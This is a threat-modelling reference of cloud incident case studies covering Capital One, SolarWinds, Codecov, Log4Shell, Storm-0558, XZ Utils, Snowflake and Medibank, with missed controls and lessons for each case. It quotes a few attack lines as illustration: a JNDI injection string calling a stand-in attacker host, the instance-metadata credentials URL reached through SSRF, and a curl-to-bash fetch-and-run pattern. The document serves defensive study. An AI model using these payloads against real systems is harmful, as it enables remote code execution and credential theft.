# Cloud-Native Incident Case Studies

> Sources, per case: DOJ filings and AWS post-incident analyses for Capital One 2019; *KrebsOnSecurity* (August 2019); CISA AA20-352A (17 December 2020), CrowdStrike *SUNSPOT Malware: A Technical Analysis* (11 January 2021), Mandiant *Highly Evasive Attacker Leverages SolarWinds Supply Chain* (December 2020); Codecov *Bash Uploader Security Update* and *April 2021 Post-Mortem* (`about.codecov.io/security-update/`); CISA *Apache Log4j Vulnerability Guidance* (2021); Microsoft MSRC *Results of Major Technical Investigations for Storm-0558 Key Acquisition* (September 2023; updated 12 March 2024); US CSRB *Review of the Summer 2023 Microsoft Exchange Online Intrusion* (final report, 20 March 2024); Andres Freund disclosure of CVE-2024-3094 (29 March 2024); Red Hat / Debian / SUSE advisories on XZ Utils; Datadog Security Labs *XZ Utils backdoor* analysis (April 2024); Mandiant / Google Cloud *UNC5537 Targets Snowflake Customer Instances* (June 2024); Snowflake *Detecting and Preventing Unauthorized User Access* (2024); Office of the Australian Information Commissioner (OAIC) determinations and findings on Optus 2022 / Medibank 2022; *Cyber Daily*, *Help Net Security*, *Bleeping Computer* coverage 2022–2024. Current threat-report editions referenced for cross-cutting patterns: Verizon DBIR 2026 (19 May 2026); Mandiant M-Trends 2026 (March 2026); CrowdStrike Global Threat Report 2026 (24 February 2026); Wiz Cloud Threats Retrospective 2026; Sysdig Cloud-Native Security and Usage Report 2026; Datadog State of Cloud Security 2025. <!-- Audited 2026-05-20: corrected CSRB final-report date to 20 March 2024 per cisa.gov, retrieved 2026-05-20; removed dead apr-2021-post-mortem URL; refreshed cross-cutting threat-report editions. --> <!-- Audited 2026-09-16: Sysdig updated 2025 → 2026 edition (16 April 2026); Datadog 2025 confirmed still latest; DBIR 2026, M-Trends 2026, CrowdStrike GTR 2026 confirmed current; all incident post-mortem citations historical and unchanged; OAIC v Medibank still before the Federal Court; retrieved 2026-09-16 -->

Real incidents are the strongest argument for the threats this skill catalogues. Each case below follows the same structure: *what happened*, *which threat-model categories were missed*, *what to apply to your own modelling*. Use these as worked examples when explaining to a stakeholder why a particular threat is worth taking seriously.

For Shostack-era worked examples, see `case-studies.md`. For AI/ML case studies, see `ai-case-studies.md`. For ATLAS-style adversary chain narrative, see `mitre-atlas.md` §5.

## Table of contents

1. Capital One (2019) — SSRF, IMDSv1, over-permissive IAM role
2. SolarWinds (2020) — supply chain via build-time SUNSPOT
3. Codecov (2021) — Bash Uploader and CI/CD credential exfiltration
4. Log4Shell (2021) — ubiquitous-dependency RCE
5. Microsoft Storm-0558 (2023) — signing-key forgery and cross-tenant access
6. XZ Utils CVE-2024-3094 (2024) — slow-burn maintainer compromise
7. Snowflake customer breaches (2024) — credentials and no MFA
8. Medibank (2022, Australia) — contractor credentials, no MFA on VPN
9. Patterns and cross-cutting lessons
10. Cross-references

---

## 1. Capital One (2019) — SSRF, IMDSv1, over-permissive IAM role

### What happened

In March 2019, an attacker exploited a Server-Side Request Forgery (SSRF) vulnerability in a Capital One web application firewall running on EC2. The WAF, configured as a reverse proxy, was tricked into making a request to the local AWS Instance Metadata Service (IMDSv1) at `http://169.254.169.254/latest/meta-data/iam/security-credentials/`. The IMDS returned the IAM role's STS credentials. The role (`ISRM-WAF-Role`) had broad `s3:GetObject` and `s3:ListBucket` permissions. Using the credentials, the attacker listed and downloaded ~100 million records from S3 over the next four months. Detection came in July 2019 via an external tip-off, not internal alerts. (Sources: DOJ filings; AWS post-incident analysis; *KrebsOnSecurity* 2019.)

### Categories missed

- **Workload identity / least privilege.** The WAF role had access to far more than the WAF needed — `s3:GetObject` against buckets that were not the WAF's. (`cloud-iam-and-identity.md` §2.)
- **IMDSv1 not deprecated.** The instance metadata service was reachable to *any* HTTP client on the instance, including a request originating from an SSRF. (`cloud-iam-and-identity.md` §4.)
- **SSRF in the WAF code.** A classic OWASP A10:2021 *Server-Side Request Forgery* issue (folded into A01:2025 *Broken Access Control* in the 2025 edition), but in the WAF rather than the protected app. (`attack-libraries.md` OWASP Top Ten.) <!-- Audited 2026-09-16: OWASP Top Ten category reference pinned to edition per owasp.org/Top10/2025/, retrieved 2026-09-16 -->
- **No detective control.** Anomalous S3 read patterns by `ISRM-WAF-Role` (listing 700+ buckets, downloading 100M records) were not alerted on. (`cloud-native-mitigations.md` §8.)

### Apply to your own modelling

- Treat every IAM role's policy as part of the threat model. Annotate the DFD with the permissions; STRIDE the role.
- Require IMDSv2 (session tokens) on every EC2 instance. Detect IMDSv1 use and block via SCP / Azure Policy.
- For pods: block egress to 169.254.169.254 from pods that don't need it; use IRSA / Workload Identity for those that do.
- Build detection on anomalous data-volume / bucket-listing patterns per role.

---

## 2. SolarWinds (2020) — supply chain via build-time SUNSPOT

### What happened

Beginning at least March 2020, a sophisticated actor (later attributed by the US Government to Russian SVR; tracked by Microsoft as Midnight Blizzard, MITRE as G0016 APT29 / UNC2452) compromised SolarWinds's build environment. Custom malware named **SUNSPOT** monitored the running build processes of the Orion product; at the moment the build compiled, SUNSPOT replaced a source file with a backdoored version containing the **SUNBURST** backdoor. The backdoor was then signed legitimately by SolarWinds and distributed via authentic update channels. Up to ~18,000 customers received the trojanised update; a much smaller, targeted subset (~100) saw follow-on intrusion activity. Detection came in December 2020 by FireEye/Mandiant noticing anomalous activity in their own environment. CISA published Alert AA20-352A on 17 December 2020.

### Categories missed

- **Build pipeline as production infrastructure.** Source-code custody and build-environment isolation were inadequate. (`cicd-overview.md` §§2, 4; `build-environment-threats.md` §6; `cicd-case-studies.md` §1.)
- **Provenance and attestation absent.** No SLSA-style verifiable provenance; downstream consumers had no way to detect that the artefact came from a tampered build process. (`container-supply-chain.md` §6.)
- **Excessive downstream trust.** Many enterprises auto-updated SolarWinds Orion to the latest version with no in-depth review of changes. (`cicd-overview.md`; `dependency-and-registry-threats.md` §4.)
- **Detection lag.** The intrusion ran undetected for 9+ months across hundreds of victims. The pipeline had no run-time integrity monitoring. (`cloud-native-mitigations.md` §§4, 8.)
- **Lateral movement post-compromise.** SUNBURST established C2; follow-on TEARDROP and RAINDROP loaders pivoted into cloud identity providers (Azure AD / Microsoft 365), eventually issuing forged SAML tokens — the *Golden SAML* technique that connects directly to `cloud-iam-and-identity.md` §5.

### Apply to your own modelling

- The build pipeline is in scope. Model the build environment as production; STRIDE per element.
- Generate and verify SLSA provenance — at minimum L2, ideally L3.
- Treat third-party-software updates as scoped change events; staged rollouts; signature verification at consumption.
- Build detection on anomalous outbound network connections from build artefacts in production.

---

## 3. Codecov (2021) — Bash Uploader and CI/CD credential exfiltration

### What happened

In January 2021, an attacker discovered a credential leak in Codecov's Docker-image build process that allowed them to extract the credentials needed to modify Codecov's `Bash Uploader` script. They added a single line to the script (on line 525 of an 1800-line file) that exfiltrated all environment variables from CI runners using the uploader to an attacker-controlled host. The modified script remained undetected for ~2 months. A customer noticed a discrepancy between the script's SHA on the Codecov website and on GitHub, and reported it on 1 April 2021.

The attacker's haul: any secrets, tokens, credentials, and keys that Codecov customers passed through their CI runner environment — across 23,000 customers, many of whom were running their full CI/CD pipelines under Codecov instrumentation.

### Categories missed

- **CI/CD secrets exposed via instrumentation.** Codecov's bash uploader had access to the runner environment by design — and that environment held customer-side secrets. Customer-side trust of Codecov was implicit. (`build-environment-threats.md` §4; `cicd-case-studies.md` §2.)
- **Artefact integrity not verified by consumers.** Customers ran `bash <(curl https://codecov.io/bash)` — fetching and executing remote code without integrity verification. (`container-supply-chain.md` §5; OWASP CICD-SEC-9 *Improper Artifact Integrity Validation*.)
- **CI as a privileged identity.** A compromised CI runner is functionally a compromised workload identity with whatever cloud permissions the CI federation gives it. (`cloud-iam-and-identity.md` §3.)
- **Third-party trust on critical path.** Codecov sat inside the trust boundary of 23,000 customers; many had no contingency plan for Codecov compromise. (OWASP CICD-SEC-8 *Ungoverned Usage of 3rd Party Services*.)

### Apply to your own modelling

- Every third-party Action / integration in CI is part of your threat surface; threat-model it.
- Pin all third-party scripts and Actions by commit SHA, not tag. Verify checksums.
- Use OIDC-federated short-lived credentials in CI; rotate aggressively.
- Restrict CI runner secret access to the minimum needed for each step; isolate secret-bearing jobs.

---

## 4. Log4Shell (2021) — ubiquitous-dependency RCE

### What happened

On 24 November 2021, Chen Zhaojun of Alibaba Cloud's security team disclosed CVE-2021-44228 to the Apache Software Foundation: a pre-authentication RCE in Apache Log4j 2 (versions 2.0-beta-9 through 2.14.1). Log4j had silently accepted JNDI-LDAP lookups in any logged string for years — `${jndi:ldap://attacker.com/a}` in a User-Agent header, a username, an exception message — and the attacker-supplied LDAP server could return arbitrary Java code that the JVM would execute. CVSS 10.0. Public disclosure on 10 December 2021 triggered immediate mass exploitation by Mirai, Kinsing, and many ransomware groups.

Cloud impact: AWS, Azure, Google Cloud services widely affected (in their managed services and their customers' workloads); ten days after disclosure only ~45% of vulnerable cloud workloads were patched on average. Apache Log4Shell ran through every layer of cloud-native architecture: managed Java services, Java-based ML pipelines, Java sidecars in Kubernetes, Java-based CI/CD plugins, Java-based observability agents.

### Categories missed

- **Dependency-graph awareness.** Most operators did not know they were running Log4j, because Log4j was transitively included via dozens of other libraries.
- **SBOM consumption.** With SBOMs and continuous monitoring, the dependency map would have been queryable. (`container-supply-chain.md` §8.)
- **Egress filtering.** Vulnerable services that could not make outbound LDAP calls to attacker-controlled servers were materially safer; many cloud-native deployments allowed unrestricted egress. (`cloud-data-network-mesh.md` §3.)
- **Runtime detection.** Exploit attempts (string patterns; outbound LDAP from Java processes) were detectable; runtime security with strong egress monitoring catches the exploit even before patching. (`cloud-native-mitigations.md` §4.)

### Apply to your own modelling

- Maintain SBOMs continuously, not just at release. Query them when CVEs land.
- Egress-filter pods and functions by default; allow-list only the destinations they need.
- Run-time detection on syscall and network patterns (process spawning shells; outbound to unusual destinations) catches what isn't yet patched.
- Patching policies that target ubiquitous-dependency CVEs in days, not months.

---

## 5. Microsoft Storm-0558 (2023) — signing-key forgery and cross-tenant access

### What happened

Beginning May 2023, the China-based threat actor Microsoft tracks as **Storm-0558** used an inactive Microsoft Account (MSA) consumer signing key to forge authentication tokens for Microsoft Exchange Online. The key, issued 2016, was designed to sign tokens *only for consumer accounts* — but a previously unknown vulnerability in Microsoft's token-validation logic allowed forged tokens to be accepted for enterprise accounts as well. The actor accessed unclassified mailboxes in ~25 organisations, including senior US officials' accounts. Microsoft detected the activity in June 2023 after a customer notification, disclosed publicly in July, and published a technical investigation in September 2023.

The US Cyber Safety Review Board (CSRB) published its final report on 20 March 2024. The CSRB concluded that *"this intrusion should never have happened"* and that *"Storm-0558 was able to succeed because of a cascade of security failures at Microsoft"*. CSRB issued 25 recommendations (16 directed to Microsoft) including mandatory automated key rotation, full audit logging available to all customers without paid upgrades, and a public root-cause-analysis standard for cloud incidents. The CSRB also noted Microsoft initially blogged that the key was likely stolen via a crash-dump exfiltration, then quietly corrected the post (12 March 2024) to acknowledge there was no evidence for that hypothesis — *"how the actor acquired the signing key remains a subject of ongoing investigation"*. <!-- Audited 2026-05-20: CSRB final-report date corrected from 2 April 2024 to 20 March 2024. -->

### Categories missed

- **Signing-key custody.** A 2016 signing key remained valid for 7 years and was accessible to engineers in debugging environments. (`cloud-iam-and-identity.md` §6.)
- **Cross-trust-domain token acceptance.** A consumer-scoped key signed tokens accepted by enterprise-scoped services. A scoping bug in token validation cascaded to total impact. (`cloud-iam-and-identity.md` §5.)
- **Customer-side detection lag.** Customers had no audit log of token issuance to their tenant; they could not have detected forged tokens themselves. CSRB recommendation: customer-accessible audit logging by default.
- **Provider transparency on root cause.** Microsoft's initial public account was found to be unsupported; the CSRB explicitly criticised this.

### Apply to your own modelling

- Rotate signing keys automatically. Long-lived signing keys are a single-point-of-failure for the entire trust chain.
- Validate token issuer, audience, and tenant scope on every authentication; never assume a token signed by issuer X is necessarily intended for service Y.
- Customer-accessible audit logging is a non-functional requirement for any cloud platform you operate. Without it, customer-side incident response is impossible.
- Treat the trust path from your IdP / signing infrastructure as inside the threat model. STRIDE the key custody process.

---

## 6. XZ Utils CVE-2024-3094 (2024) — slow-burn maintainer compromise

### What happened

On 29 March 2024, PostgreSQL developer Andres Freund disclosed a backdoor in XZ Utils 5.6.0 and 5.6.1 that he had discovered while investigating 500 ms latency on Debian sid sshd. CVE-2024-3094 (CVSS 10.0). The backdoor was introduced by a contributor (`Jia Tan`) who had joined the project in 2021 and gained co-maintainer status through patient, technically credible contributions over ~2 years. The malicious code modified `liblzma`'s build process so that when `sshd` indirectly loaded `liblzma` via `libsystemd` (via a common Debian/RHEL patch), it replaced the function pointer for `RSA_public_decrypt` with malicious code that extracted a command from the authenticating client's certificate (verified with the threat actor's key) and passed it to `system()` for pre-authentication RCE.

Discovery was incidental — Freund noticed unusual sshd CPU and the 500 ms latency, traced it to liblzma, and read the obfuscated code in the test corpus of the upstream tarballs. The backdoored versions had reached unstable Linux distributions (Debian sid, Fedora Rawhide, openSUSE Tumbleweed) but had not yet reached stable LTS distributions broadly. Attribution: undisclosed; pattern (multi-year patience, OPSEC) is characteristic of a state-aligned actor.

### Categories missed

- **Maintainer-level supply chain compromise is undetectable by conventional scanners.** Signatures verified; commits passed code review by the compromised maintainer. (`container-supply-chain.md` §9.)
- **Critical OSS dependencies have lone maintainers.** XZ Utils' original maintainer (Lasse Collin) had reached out for help due to mental-health stress; the situation that produced co-maintainer status was sociotechnical, not just technical.
- **Build-process tampering.** The malicious code wasn't in the source code that humans read — it was in `m4` macros and test files used by the build process. Reviewers reading the source missed it.
- **Defence-in-depth at runtime.** Even with a backdoored sshd, defence-in-depth (no public sshd on the Internet; bastion hosts with MFA; outbound proxies; EDR on critical-path binaries; runtime detection) constrains exploitation.

### Apply to your own modelling

- The supply-chain threat model must include maintainer-account compromise, including slow-burn scenarios that conventional code review will not catch.
- Critical OSS dependencies are part of your infrastructure — invest in their health (sponsorship, contributor verification, multi-maintainer review). OpenSSF Alpha-Omega is one programme; corporate contribution to upstream critical dependencies is another.
- Use OpenSSF Scorecard and Best Practices Badge as inputs into dependency selection.
- Defence in depth at runtime: don't expose sshd directly; egress-filter; monitor for unusual behaviour by even trusted binaries.

---

## 7. Snowflake customer breaches (2024) — credentials and no MFA

### What happened

In April–June 2024, the threat actor Mandiant tracks as **UNC5537** accessed Snowflake customer instances of ~165 organisations using stolen customer credentials. The credentials were obtained primarily via infostealer-malware campaigns targeting non-Snowflake-owned systems dating back to 2020 — endpoints with Snowflake passwords saved in browsers or kept in plain-text files, where the infostealer extracted them.

The breaches were facilitated by three customer-side configurations:

1. **No multi-factor authentication.** Affected accounts authenticated with username + password only.
2. **Stale credentials.** Passwords had not been rotated for years, in some cases.
3. **No network allow-lists.** Snowflake instances accepted authentication from any IP.

Victims included AT&T, Ticketmaster/Live Nation, Santander, LendingTree, Advance Auto Parts, Neiman Marcus, Bausch Health. Data was extorted and sold on cybercriminal marketplaces. Snowflake's response was that the breaches were customer-configuration failures, not a compromise of the Snowflake platform itself. Snowflake subsequently made MFA stronger (eventually mandatory).

### Categories missed

- **MFA not enforced on data-warehouse-tier identities.** The single highest-impact account class — accounts that can read every customer record — secured by passwords alone. (`cloud-iam-and-identity.md` §2.)
- **Credential rotation absent.** Passwords years old. (`cloud-iam-and-identity.md` §6.)
- **No network allow-lists.** Authentication accepted from any IP. (`cloud-data-network-mesh.md` §1.)
- **Infostealer threat under-modelled.** Endpoint-side credential theft is a dominant 2023–2025 initial-access vector; many cloud-data-platform customers had no detection coverage on endpoint credential extraction. (`mitre-attack-cloud-and-containers.md` T1078.)
- **No anomaly detection on auth patterns.** Tens of accounts authenticating from unusual geographies, ASNs, ISPs — detectable with provider-side or customer-side controls; not enforced.

### Apply to your own modelling

- MFA mandatory on any identity that can read sensitive data. No exceptions for "service accounts" — they need workload identity, not passwords.
- Network allow-lists on data-tier services; reject auth from unexpected IP ranges.
- Detection on auth-pattern anomalies (impossible travel, new device, new ASN).
- Treat endpoint compromise as in-scope; infostealer-resident credentials are a dominant pivot path.

---

## 8. Medibank (2022, Australia) — contractor credentials, no MFA on VPN

### What happened

In August 2022, a Medibank IT-service-desk contractor saved Medibank network credentials in a personal browser profile on their work computer. The profile synced to the contractor's home computer, which became infected with infostealer malware. The malware extracted the credentials. On 12 August 2022, the attacker authenticated to Medibank's Microsoft Exchange server using the stolen credentials, then on the Medibank Palo Alto Networks GlobalProtect VPN — which did not require MFA. EDR generated multiple alerts on 24–25 August that were not properly triaged or escalated. The attacker had network access through mid-October. On 11 October Medibank's SOC triaged a ProxyNotShell alert; on 16 October realised data had been exfiltrated. 520 GB of data was stolen: personal information, addresses, phone numbers, email addresses, Medicare numbers, passport numbers, health-related information, and claims data for 9.7 million current and former customers.

The Office of the Australian Information Commissioner (OAIC) brought civil-penalty proceedings against Medibank in 2024 under the Privacy Act 1988 (Cth), alleging the failure to implement multi-factor authentication on the VPN was a serious or repeated interference with privacy. The matter remains before the Federal Court as of September 2026. <!-- Audited 2026-09-16: OAIC v Medibank proceedings confirmed ongoing per source-verification table, retrieved 2026-09-16 -->

### Categories missed

- **VPN authentication without MFA.** A foundational Essential Eight maturity-level-zero failure; one of the ASD's *Essential Eight* mitigations is mandatory MFA. (`requirements-cookbook.md`.)
- **Endpoint privacy boundary.** Personal home computer storing work credentials, then infected — the trust boundary between personal and corporate device was breached.
- **EDR alert triage.** Multiple alerts in late August, no triage or escalation; detection without response is detection theatre. (`cloud-native-mitigations.md` §8.)
- **Privileged contractor accounts.** Service-desk contractors with both standard and admin access — a privilege-management failure (`cloud-iam-and-identity.md` §2).
- **No anomaly detection on VPN auth.** New device, new ASN, new geography — none triggered.

### Apply to your own modelling

- MFA mandatory on every external access path, especially VPN and PAM. Australia's *Essential Eight Maturity Model* now mandates MFA on internet-facing services at maturity level one.
- Endpoint security expectations explicit in contractor contracts; treat unmanaged endpoints as untrusted.
- Alert triage SLOs. An EDR alert that goes 30 days without triage is operationally equivalent to no alert.
- Detection on first-time-from-IP, first-time-from-ASN, impossible-travel authentication events.

---

## 9. Patterns and cross-cutting lessons

Across these eight incidents, six patterns recur:

1. **Credentials and vulnerability exploitation are co-dominant initial-access vectors.** Snowflake 2024, Medibank 2022, parts of SolarWinds, parts of Storm-0558 are credential-driven; Capital One 2019 and Log4Shell 2021 are exploitation-driven. The 2026 Verizon DBIR identifies vulnerability exploitation (~31% of breaches) as having overtaken credential theft as the top entry vector — but both remain in the top two and frequently chain together. Credential hygiene (rotation, MFA, federation, infostealer awareness) and aggressive patching of edge-facing software are equally important for cloud-native risk. <!-- Audited 2026-05-20: updated to reflect DBIR 2026 finding. -->
2. **The IAM policy is part of the threat model.** Capital One 2019 was an IAM-policy failure as much as an SSRF failure. (`cloud-iam-and-identity.md`.)
3. **CI/CD is production.** SolarWinds, CodeCov, and the XZ Utils pattern all originate at the build/source stage. (`cicd-overview.md`; `cicd-case-studies.md`.)
4. **Detection lags vary widely; supply-chain compromises stretch into months.** SolarWinds 9 months; CodeCov 2 months; Medibank 2 months; Storm-0558 ~1 month. Mandiant M-Trends 2026 reports a *global median* dwell time of 14 days, but supply-chain and identity-compromise scenarios remain in the months. Build detection that runs continuously and assume time-to-detect = months for supply-chain threats, then design accordingly. <!-- Audited 2026-05-20: M-Trends 2026 median dwell-time updated. -->
5. **The provider-tenant boundary is often misunderstood.** Storm-0558 (provider-side failure cascading to tenants), Snowflake 2024 (tenant-side configurations failing despite provider-side hardening). Map the shared-responsibility line on the threat model.
6. **Defence in depth still matters.** No single control would have prevented every case — but multiple compensating controls (network egress filtering, anomaly detection, runtime security, MFA, least privilege) reliably constrain blast radius even when one fails.

For the matching positive prescription — Zero Trust, workload identity, policy as code, runtime security, signing, secrets management — see `cloud-native-mitigations.md`.

---

## 10. Cross-references

- For Shostack-era worked examples, see `case-studies.md`.
- For AI/ML incidents, see `ai-case-studies.md`.
- For the threats categorised by adversary lens, see `mitre-attack-cloud-and-containers.md` §5 (named groups).
- For the threats categorised by STRIDE letter, see `stride.md` and the per-domain references in this extension.
- For controls and mitigations, see `cloud-native-mitigations.md`.
- For requirements that codify "MFA mandatory, IAM least privilege, supply-chain attestation", see `requirements-cookbook.md`.

[Gap — incident analyses are point-in-time. Where attribution or root cause remained unresolved at retrieval (May 2026) — notably Storm-0558 key-acquisition path, full XZ Utils attribution — this file says so. Re-check vendor and CSRB updates if these incidents anchor a critical claim.]
